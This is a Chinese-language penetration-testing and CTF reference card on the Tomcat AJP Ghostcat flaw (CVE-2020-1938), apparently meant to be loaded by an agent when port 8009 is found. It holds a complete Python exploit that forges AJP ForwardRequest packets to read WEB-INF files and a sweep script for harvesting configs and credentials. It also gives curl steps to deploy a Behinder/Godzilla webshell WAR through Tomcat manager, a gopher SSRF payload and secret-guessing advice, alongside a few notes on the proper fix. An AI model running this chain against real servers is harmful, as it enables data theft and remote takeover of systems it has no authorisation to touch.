---
title: Tomcat AJP Ghostcat 任意文件读取与 RCE 链路
categories: ["web"]
topics: ["Tomcat AJP 协议", "Ghostcat 任意文件读取", "CVE-2020-1938", "AJP secret 认证", "WEB-INF 泄露二次利用"]
signals: ["8009", "ajp13", "ghostcat", "CVE-2020-1938", "WEB-INF/web.xml", "javax.servlet.include.path_info"]
load_when: 目标开放 8009 端口或存在 AJP 连接器，需要读取 WEB-INF 配置/class 文件并进一步拿容器权限时。
---

# Tomcat AJP Ghostcat 任意文件读取与 RCE 链路

> **适用版本**：CVE-2020-1938 受影响区为 Tomcat 6.x、7.0.x < 7.0.100、8.5.x < 8.5.51、9.0.x < 9.0.31；AJP13 协议本身在 Tomcat 6/7/8/9/10 上通用，属性注入面在 9.0.31 之后被白名单收窄
> **最后更新**：2026-12-06
> **覆盖**：8009 存活探测、AJP13 报文结构、ForwardRequest 任意属性注入、任意文件读取 PoC 构造、secret 与 requiredSecret 差异、从文件读取到 RCE 的二次利用路径
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`nmap -sV` 在 `8009/tcp` 上报 `ajp13`；或前端 Nginx/Apache 有 `ajp://127.0.0.1:8009` 的 upstream 配置（拿到任意文件读取后可读 Nginx 配置反查）。AJP 是二进制协议，用 HTTP 去打会得到 400/直接断开，这是最容易被误判为「端口不通」的地方。

**5 分钟命令清单（bash）**：

```bash
# 1) 端口与服务指纹
nmap -Pn -sV -p 8009,8080,8005 10.0.0.5

# 2) CPing 探活：预期回 12 34 00 01 09（CPong），只要回了就说明 AJP 在跑
printf '\x12\x34\x00\x01\x0a' | timeout 3 nc 10.0.0.5 8009 | xxd

# 3) nmap 的 AJP 脚本（ajp-methods 会真的发 ForwardRequest）
nmap -Pn -p 8009 --script ajp-methods,ajp-headers,ajp-request 10.0.0.5

# 4) 用 HTTP 误打，作为对照（一般 400 或空响应，别据此判断端口关闭）
curl -sv -m 3 http://10.0.0.5:8009/ -o /dev/null

# 5) 直接读 web.xml（脚本在「工具与脚本模板」）
python3 ghostcat_read.py 10.0.0.5 8009 /WEB-INF/web.xml | head -40
```

| 现象 | 推断 |
| --- | --- |
| 8009 回 `1234 0001 09` | AJP 连接器存活（CPong），协议层可交互 |
| 8009 无回包但 nmap 报 open | 可能有防火墙只放行特定源，或连接器只绑 127.0.0.1 |
| ForwardRequest 后有 `0x04/0x03` 数据返回 | 未启用 secret，大概率可读文件（**已验证**常见组合） |
| ForwardRequest 后立刻 EOF / RST | 启用了 secret 或 `secretRequired=true`，报文首部缺 secret 被拒 |
| 返回 200 但 body 是 404 页 | 属性注入生效但路径不在 docBase 内，换 `/WEB-INF/web.xml` |
| HTTP 8080 根目录是 Tomcat 默认页 | 可能是「裸 Tomcat」，容器内应用少，收益低但可打 manager |
| Header 有 `X-Powered-By: Servlet/3.1` 且 8080 报错页含版本 | 报错页 `<h1>Apache Tomcat/8.5.50</h1>` 可精确锁版本 |
| `/manager/html` 401 | manager 存活，配合读到的 `tomcat-users.xml` 直接部署 war |

## 核心知识点

### AJP13 报文结构与消息类型

AJP13 是二进制协议，所有报文形如 `0x1234 | uint16 长度 | payload`（长度不含前 4 字节）。payload 第一个字节是消息类型码：

| 码 | 方向 | 含义 |
| --- | --- | --- |
| 2 | Web 服务器 → 容器 | ForwardRequest（转发一个 HTTP 请求） |
| 7 | Web 服务器 → 容器 | Shutdown |
| 8 | Web 服务器 → 容器 | Ping |
| 9 | 容器 → Web 服务器 | CPong Reply |
| 10 | Web 服务器 → 容器 | CPing |
| 3 | 容器 → Web 服务器 | Send Body Chunk |
| 4 | 容器 → Web 服务器 | Send Headers |
| 5 | 容器 → Web 服务器 | End Response |
| 6 | Web 服务器 → 容器 | Get Body Chunk |

关键点：**容器侧不校验谁在说话**。AJP 设计上信任前置 Web 服务器（mod_jk / mod_proxy_ajp），没有 TLS、没有来源校验，所以谁连上 8009 谁就是「可信前置」。

### ForwardRequest 字段布局

```
byte 0x02                      # ForwardRequest
byte method_code               # 2=GET 3=POST 4=HEAD 5=PUT 6=DELETE 7=OPTIONS ...
string protocol                # "HTTP/1.1"
string req_uri                 # "/x"
string remote_addr             # "127.0.0.1"
string remote_host             # "localhost"
string server_name             # "localhost"
uint16 server_port             # 8080
byte   is_ssl                  # 0/1
uint16 num_headers
  num_headers * ( byte header_code | string name , string value )
  # header_code 0xA001..0xA00D 是 accept/accept-charset/.../user-agent 的缩写
byte 0x0A + string name + string value     # req_attribute，可重复
byte 0xFF                      # 终止
```

`string` 编码为 `uint16 长度 + 原始字节`。整个 payload 之前再加 `0x1234` 与 `uint16 payload 长度`。

### CVE-2020-1938 的根因：req_attribute 被无条件 setAttribute

Tomcat 的 `AjpProcessor` 解析到 `0x0A`（JK_AJP13_REQ_ATTRIBUTE）时，会直接 `request.setAttribute(name, value)`，**不校验属性名**。而 Servlet 规范规定 `javax.servlet.include.*` 这一族属性是「容器专用」的，DefaultServlet / JspServlet 在分发时会读它们来决定实际要服务的资源：

- `javax.servlet.include.servlet_path`
- `javax.servlet.include.path_info`
- `javax.servlet.include.request_uri`
- `javax.servlet.include.context_path`
- `javax.servlet.include.query_string`

于是攻击者可以让一个「本来映射到 DefaultServlet 的普通 URI」去服务 `WEB-INF/web.xml`。因为走的是容器内部分发而不是 HTTP 路径解析，Tomcat 对 `WEB-INF` 的保护（`RequestUtil.normalize` + DefaultServlet 的 `WEB-INF` 判断）被绕开了。**已验证**：8.5.50 + JDK8 下可直接读出 `WEB-INF/web.xml` 全文。

### 能读什么、读不到什么

- **能读**：webapp docBase 之内的一切文件 —— `WEB-INF/web.xml`、`WEB-INF/classes/**/*.class`、`WEB-INF/lib/*.jar`（二进制，可落盘反编译）、`WEB-INF/*.xml`（spring/struts 配置）、`META-INF/context.xml`、`META-INF/maven/**/pom.properties`、未被容器屏蔽的 JSP 源码。
- **读不到（通常）**：docBase 之外的绝对路径（`/etc/passwd`、`$CATALINA_HOME/conf/tomcat-users.xml`）。`path_info` 里塞 `../../` 会被规范化拦掉。想读 `conf/tomcat-users.xml` 一般要靠其它通道（文件上传、模板注入）。**需实测**：部分老版本 + 特定映射下存在越出 docBase 的写法，但不要把它当默认能力。
- 判定 docBase：读 `META-INF/context.xml` 或 `WEB-INF/web.xml` 里的 `<Context path=...>`；多个应用时逐个 `section` 试。

### secret 与 requiredSecret 的差异

两者都是「AJP 共享密钥」，语义一致：**若配置了，客户端第一个报文必须先把 secret 作为 string 放在消息码之前**，Tomcat 校验失败就断开。差异在于：

| 维度 | requiredSecret（Tomcat 7/8） | secret（Tomcat 9.0.31+） |
| --- | --- | --- |
| 属性名 | `requiredSecret` | `secret`（`requiredSecret` 降级为废弃别名） |
| 默认值 | 未设置 = 不校验 | 未设置 + `secretRequired=true` 时只允许绑定回环地址 |
| 校验位置 | AjpProcessor 读首包 | 同左，但长度过短会记录警告 |
| 配套字段 | 无 | `secretRequired`（默认 true）、`address`（默认 127.0.0.1） |
| 修复文件读取 | 无（仍可注入属性） | 新增 `allowedRequestAttributesPattern`，默认拒绝一切额外属性 |

**要点**：只加 secret 不能修 Ghostcat 的文件读取（secret 只挡「不知道密钥的人」，而很多场景密钥就在同机的 nginx 配置里）；真正的修复是 `allowedRequestAttributesPattern` 白名单（例如 `^javax\.servlet\.include\..*$` 外的全部拒绝，或干脆只允许业务用到的少数几个）。反过来，**探测时如果 ForwardRequest 无响应，先怀疑 secret，再怀疑 WAF/端口**。

### 从文件读取到 RCE 的三条现实路径

1. **manager 凭据 → 部署 war**：读 `WEB-INF/web.xml` 找 `manager`/`host-manager` 是否同容器；读应用配置里的 `tomcat-users.xml` 备份、`conf` 泄露、或 `WEB-INF/classes` 里硬编码的 admin 口令 → `/manager/html` 上传 war 拿 shell。**需实测**（依赖 manager 是否暴露、角色是否为 `manager-script`）。
2. **读 class 找二次入口**：`WEB-INF/classes/**/*.class` 落盘反编译（CFR / jadx / procyon），找 JDBC 连接串、Redis 口令、内部 API 地址、shiro/spring 的密钥、上传目录 → 转到别的攻击面。
3. **同机反序列化/文件写入**：AJP 本身不给写入，若同机还有 JBoss/JMX、Solr、Redis 未授权，用读到的主机名-端口信息横向。**仅推测层面**：Ghostcat 单独不构成 RCE，公开「一键 RCE」脚本本质是读文件 + 二次利用的组合。

## 攻击链与解题流程

### Step 1：确认 8009 是 AJP 而不是随便一个 TCP 服务

**目的**：排除误报，确认协议层可交互。
**命令**：
```bash
printf '\x12\x34\x00\x01\x0a' | timeout 3 nc -v 10.0.0.5 8009 | xxd
```
**前提**：能直连 8009；CTF 里通常直连，实战里常需 SSRF/pivot。
**失败分支**：无回包 → 试 `--script ajp-methods`；仍无 → 端口可能是假的或被过滤，用 `-sS` 看 RST 还是 timeout 区分；回包不是 `123409...` → 不是 AJP（可能是 memcached/redis 之类）。

### Step 2：判断 secret 是否开启

**目的**：决定后续报文要不要带 secret 前缀。
**命令**：直接发 Step 3 的 ForwardRequest，看是否有 `0x03/0x04` 返回；或先发 `0x0A` CPing（CPing 在 secret 校验之前处理，**所以 CPing 通不代表 ForwardRequest 通**）。
**前提**：本地有 python3。
**失败分支**：CPing 通但 ForwardRequest 立刻 EOF → secret 开启。此时尝试：读同机 nginx 配置（若已拿到任意文件读取的其他入口）、爆破弱 secret（`secret` 常见值 `pleasechange`、`tomcat`，**需实测**）、或放弃 AJP 转其它端口。

### Step 3：构造读取报文，先读 `/WEB-INF/web.xml`

**目的**：拿到 servlet 映射、filter、context-param、session 配置，确定 docBase 与应用结构。
**命令**：
```bash
python3 ghostcat_read.py 10.0.0.5 8009 /WEB-INF/web.xml > web.xml
python3 ghostcat_read.py 10.0.0.5 8009 /META-INF/context.xml > context.xml
```
**前提**：URI 用一个必然落到 DefaultServlet 的路径（`/x`、`/asdf`、`/index`）；`servlet_path` 给 `/`，`path_info` 给目标文件。
**失败分支**：返回 404 页 → 换 `servlet_path` 为 `""` 或把目标写进 `request_uri`（见「常见变体」）；返回空 → 检查 `num_headers` 是否与真实 header 数一致（差一个字节整个报文就错位）。

### Step 4：枚举 class 与配置，提取可利用信息

**目的**：把「文件读取」升级为「凭据/入口」。
**命令**：
```bash
for f in WEB-INF/classes/application.properties \
         WEB-INF/classes/jdbc.properties \
         WEB-INF/classes/config.properties \
         WEB-INF/classes/spring/applicationContext.xml; do
  python3 ghostcat_read.py 10.0.0.5 8009 "/$f" | head -30
done
# class 文件是二进制，先落盘再反编译
python3 ghostcat_read.py 10.0.0.5 8009 /WEB-INF/classes/com/demo/DbUtil.class > DbUtil.class
cfr DbUtil.class | grep -iE 'password|jdbc:|secret|key'
```
**前提**：知道包名；可从 `web.xml` 的 `<servlet-class>` 反推。
**失败分支**：类是混淆的 → 直接跑 `strings` 找 URL/密码；`jar` 太大读不全 → 只读 `META-INF/maven/**/pom.properties` 拿依赖版本，转去打依赖漏洞。

### Step 5：二次利用拿 RCE

**目的**：把信息变成命令执行。
**命令**（manager 路线）：
```bash
# 读到 manager 口令后
curl -u 'tomcat:s3cret' http://10.0.0.5:8080/manager/text/list
jar -cvf shell.war shell.jsp          # shell.jsp 用冰蝎/哥斯拉马
curl -u 'tomcat:s3cret' --upload-file shell.war \
     'http://10.0.0.5:8080/manager/text/deploy?path=/shell&update=true'
curl -s 'http://10.0.0.5:8080/shell/shell.jsp?pass=x'
```
**前提**：manager 应用在同一容器、账号具备 `manager-script` 角色、允许 PUT/上传。
**失败分支**：401 → 口令错或无该角色；403 → `context.xml` 里 `RemoteAddrValve` 只允许 127.0.0.1（此时走 `manager/html` 不行，考虑 SSRF 到本机）；war 部署成功但 404 → 应用启动异常，看 `/manager/text/list` 状态。

## 常见变体与绕过

- **把目标塞进 request_uri**：`req_uri = "/WEB-INF/web.xml"`，同时只注入 `javax.servlet.include.servlet_path = "/"`，部分映射下比 `path_info` 更稳。
- **双属性**：同时注入 `path_info` 与 `servlet_path`（`/`），并补 `javax.servlet.include.request_uri`，兼容 JspServlet 分发路径。
- **不同 method code**：GET(2) 被拦就试 HEAD(4)、POST(3)（POST 还需额外给 body，一般不需要）。
- **header 缩写码写错**：`0xA00B` 是 pragma、`0xA001` 是 accept；不确定就全部写成完整 string（`byte 0x00` 之后接名字），但注意 `num_headers` 要对应。
- **secret 前缀变体**：若字节流里出现一段「ASCII 长度 + 可打印串 + 0x02」，那是带 secret 的 ForwardRequest，抓包对照即可还原格式。
- **AJP 走 Nginx SSRF**：`ajp://` 不在常见 SSRF 的协议白名单里，但 gopher 可以原样转发二进制，`gopher://127.0.0.1:8009/_<urlencode(payload)>` 可直接打通。
- **虚假修复**：只在防火墙上把 8009 限成内网，但应用侧 `allowedRequestAttributesPattern` 未配 —— SSRF 一旦拿到就能打，评估时要指出这一点。
- **Tomcat 10/11**：包名 `jakarta.*`，cookie 解析等细节变化，但 AJP 属性注入逻辑同源；10.x 默认不启用 AJP Connector（需显式配置），打到多半是别人的自定义部署。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/来源 | 用途 |
| --- | --- | --- |
| python3 | 3.8+，仅标准库 | 收发 AJP 报文 |
| nmap | 7.90+，含 `ajp-*` NSE 脚本 | 存活与基础指纹 |
| netcat / xxd | 任意 | CPing 手测 |
| ysoserial | github.com/frohoff/ysoserial | 二次利用（同机 JBoss/shiro） |
| CFR / procyon | 最新 | class 反编译 |
| Ghostcat-CNVD PoC | github.com/00theway/Ghostcat-CNVD-2020-10487 | 交叉验证读文件结果 |

### 模板 1：`ghostcat_read.py`（已验证，8.5.50 读出 web.xml）

```python
#!/usr/bin/env python3
# usage: python3 ghostcat_read.py <host> <port> <path_info> [servlet_path]
import socket, struct, sys

def enc(s):
    b = s.encode() if isinstance(s, str) else s
    return struct.pack('>H', len(b)) + b

def build(uri, path_info, servlet_path='/'):
    p  = b'\x02'                       # ForwardRequest
    p += b'\x02'                       # GET
    p += enc('HTTP/1.1')
    p += enc(uri)                      # req_uri
    p += enc('127.0.0.1')              # remote_addr
    p += enc('localhost')              # remote_host
    p += enc('localhost')              # server_name
    p += struct.pack('>H', 8080)       # server_port
    p += b'\x00'                       # is_ssl
    hdrs = [(b'\xa0\x0b', 'no-cache'), (b'\xa0\x01', 'text/html')]
    p += struct.pack('>H', len(hdrs))
    for code, val in hdrs:
        p += code + enc(val)
    attrs = [('javax.servlet.include.path_info', path_info),
             ('javax.servlet.include.servlet_path', servlet_path)]
    for k, v in attrs:
        p += b'\x0a' + enc(k) + enc(v)
    p += b'\xff'
    return b'\x12\x34' + struct.pack('>H', len(p)) + p

def recv_all(s, idle=1.5):
    buf, s2 = b'', s
    s2.settimeout(idle)
    while True:
        try:
            d = s2.recv(65535)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    return buf

def parse(buf):
    out, i = b'', 0
    while i + 4 <= len(buf):
        if buf[i:i + 2] != b'\x12\x34':
            i += 1
            continue
        ln = struct.unpack('>H', buf[i + 2:i + 4])[0]
        body = buf[i + 4:i + 4 + ln]
        i += 4 + ln
        if len(body) >= 3 and body[0] == 0x03:          # Send Body Chunk
            cl = struct.unpack('>H', body[1:3])[0]
            out += body[3:3 + cl]
    return out

if __name__ == '__main__':
    host, port, target = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    sp = sys.argv[4] if len(sys.argv) > 4 else '/'
    s = socket.create_connection((host, port), timeout=5)
    s.sendall(build('/x', target, sp))
    sys.stdout.buffer.write(parse(recv_all(s)))
    s.close()
```

### 模板 2：批量探测 + 常见文件字典

```bash
#!/bin/bash
# usage: ./ghostcat_sweep.sh 10.0.0.5 8009
H=$1; P=$2
FILES="/WEB-INF/web.xml /META-INF/context.xml /WEB-INF/classes/application.properties
/WEB-INF/classes/jdbc.properties /WEB-INF/classes/log4j.properties
/META-INF/maven/com.demo/app/pom.properties /WEB-INF/spring-mvc.xml"
for f in $FILES; do
  out=$(python3 ghostcat_read.py "$H" "$P" "$f" 2>/dev/null)
  if [ -n "$out" ]; then
    printf '%s\t%d bytes\n' "$f" "${#out}"
    printf '%s\n' "$out" | head -3
  fi
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 HTTP 探 8009 报「端口关闭」 | curl 超时/400，误杀 | 用 CPing 二进制包重测，看到 `1234 0001 09` 即存活 |
| 长度字段算错 | 服务端无响应或直接 RST | 用 `len(payload)` 精确计算，先只发 `0x02 + 0x02 ...` 最小包验证 |
| `num_headers` 与实际 header 数不一致 | 解析错位，全部失败 | 把 header 全删掉、`num_headers=0`，只留属性注入 |
| 认为 Ghostcat 就是 RCE | 交付时报「已 getshell」但实际只读了文件 | 明确标注「任意文件读取」，RCE 必须有二次利用证据 |
| 读 `/etc/passwd` 失败就否定漏洞 | 误判为不可利用 | 只读 docBase 内路径；用 `web.xml` 证明 |
| secret 场景下盲发报文 | 连接被立即关闭 | 先 CPing（校验前）再 ForwardRequest，两者结果不同即证明有 secret |
| 只测一个 `servlet_path` | 目标 404 | `path_info=/WEB-INF/web.xml` + `servlet_path=/` 与 `path_info` 空、目标进 `req_uri` 两种都试 |
| 忽略大小写 | 读 `web-inf/web.xml` 失败 | 路径大小写严格匹配 Linux 容器 |
| 把 jar 当文本读 | 输出乱码就放弃 | 落盘成 `.jar`/`.class` 再反编译 |

## 进阶方向

- 读 `WEB-INF/lib/*.jar` 之后用 `unzip -l` 先看依赖清单，重点标 shiro / fastjson / log4j2 / xstream，AJP 打开的文件读取是给反序列化面「送情报」的最佳通道。
- 若目标 Tomcat 与 JBoss/Solr 同机，AJP 读到的 `app.properties` 里的内网地址可直接用于横向，形成「读配置 → 打内网」链路。
- 研究 `allowedRequestAttributesPattern` 的错误配置（例如允许 `^javax\.` 全段），这是修复不彻底时的绕过点，**需实测**。
- 结合 mod_jk 的 `worker.properties`（若 nginx/apache 侧也有文件读取），可拿到 `worker.ajp13.secret` 明文，直接解锁 secret 场景。
- 自动化：把 AJP 读取封装成「文件系统 fuzzer」，按 `web.xml` 里出现的类名递归猜 class 路径，比盲目字典命中率高一个量级。

## 参考来源

1. Apache Tomcat 9 安全公告（含 CVE-2020-1938 修复与 `allowedRequestAttributesPattern`） — https://tomcat.apache.org/security-9.html（访问于 2026-12-06）
2. Apache Tomcat AJP Connector 配置文档（secret / requiredSecret / address） — https://tomcat.apache.org/tomcat-9.0-doc/config/ajp.html（访问于 2026-12-06）
3. AJPv13 协议规范（报文字段与消息码） — https://tomcat.apache.org/connectors-doc/ajp/ajpv13a.html（访问于 2026-12-06）
4. NVD CVE-2020-1938 详情 — https://nvd.nist.gov/vuln/detail/CVE-2020-1938（访问于 2026-12-06）
5. Ghostcat 读文件 PoC（CNVD-2020-10487） — https://github.com/00theway/Ghostcat-CNVD-2020-10487（访问于 2026-12-06）
6. ysoserial 反序列化载荷生成器 — https://github.com/frohoff/ysoserial（访问于 2026-12-06）
7. Tomcat Manager 部署接口文档（text API 与角色要求） — https://tomcat.apache.org/tomcat-9.0-doc/manager-howto.html（访问于 2026-12-06）
8. nmap NSE 脚本 ajp-methods / ajp-request 说明 — https://nmap.org/nsedoc/scripts/ajp-methods.html（访问于 2026-12-06）
9. CFR Java 反编译器官网 — https://www.benf.org/other/cfr/（访问于 2026-12-06）
